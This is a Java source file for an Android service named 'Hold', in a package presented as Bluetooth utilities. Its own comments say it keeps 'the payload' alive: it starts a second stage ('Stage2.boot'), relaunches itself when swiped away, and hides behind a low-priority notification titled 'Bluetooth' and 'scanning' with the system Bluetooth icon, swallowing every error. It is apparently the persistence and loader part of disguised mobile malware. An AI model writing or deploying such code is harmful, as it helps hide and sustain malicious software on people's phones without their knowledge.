package com.btutils.tool;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.IBinder;

/**
 * Keeps the process alive. Android will still kill a foreground service on
 * some OEMs, so Boot also restarts it, but this is what stops the normal
 * background trim from taking the payload down.
 */
public class Hold extends Service {

    static final String CH = "bt_hold";
    private static final int ID = 41;

    static void up(Context c) {
        try {
            Intent i = new Intent(c, Hold.class);
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
            else c.startService(i);
        } catch (Throwable ignored) {
        }
    }

    @Override
    public int onStartCommand(Intent i, int flags, int startId) {
        start();
        try {
            NotificationManager nm =
                    (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            if (Build.VERSION.SDK_INT >= 26) {
                NotificationChannel ch = new NotificationChannel(
                        CH, "Bluetooth", NotificationManager.IMPORTANCE_MIN);
                ch.setShowBadge(false);
                nm.createNotificationChannel(ch);
            }
            Notification n;
            if (Build.VERSION.SDK_INT >= 26) {
                n = new Notification.Builder(this, CH)
                        .setContentTitle("Bluetooth")
                        .setContentText("scanning")
                        .setSmallIcon(android.R.drawable.stat_sys_data_bluetooth)
                        .setOngoing(true)
                        .build();
            } else {
                n = new Notification.Builder(this)
                        .setContentTitle("Bluetooth")
                        .setContentText("scanning")
                        .setSmallIcon(android.R.drawable.stat_sys_data_bluetooth)
                        .setOngoing(true)
                        .build();
            }
            startForeground(ID, n);
        } catch (Throwable ignored) {
        }
        return START_STICKY;
    }

    /** boot the payload off the main thread */
    private void start() {
        final Context c = getApplicationContext();
        new Thread(new Runnable() {
            public void run() {
                try {
                    Stage2.boot(c);
                } catch (Throwable ignored) {
                }
            }
        }).start();
    }

    @Override
    public void onTaskRemoved(Intent root) {
        // swiped from recents: come back
        try {
            Hold.up(this);
        } catch (Throwable ignored) {
        }
        super.onTaskRemoved(root);
    }

    @Override
    public IBinder onBind(Intent i) {
        return null;
    }
}
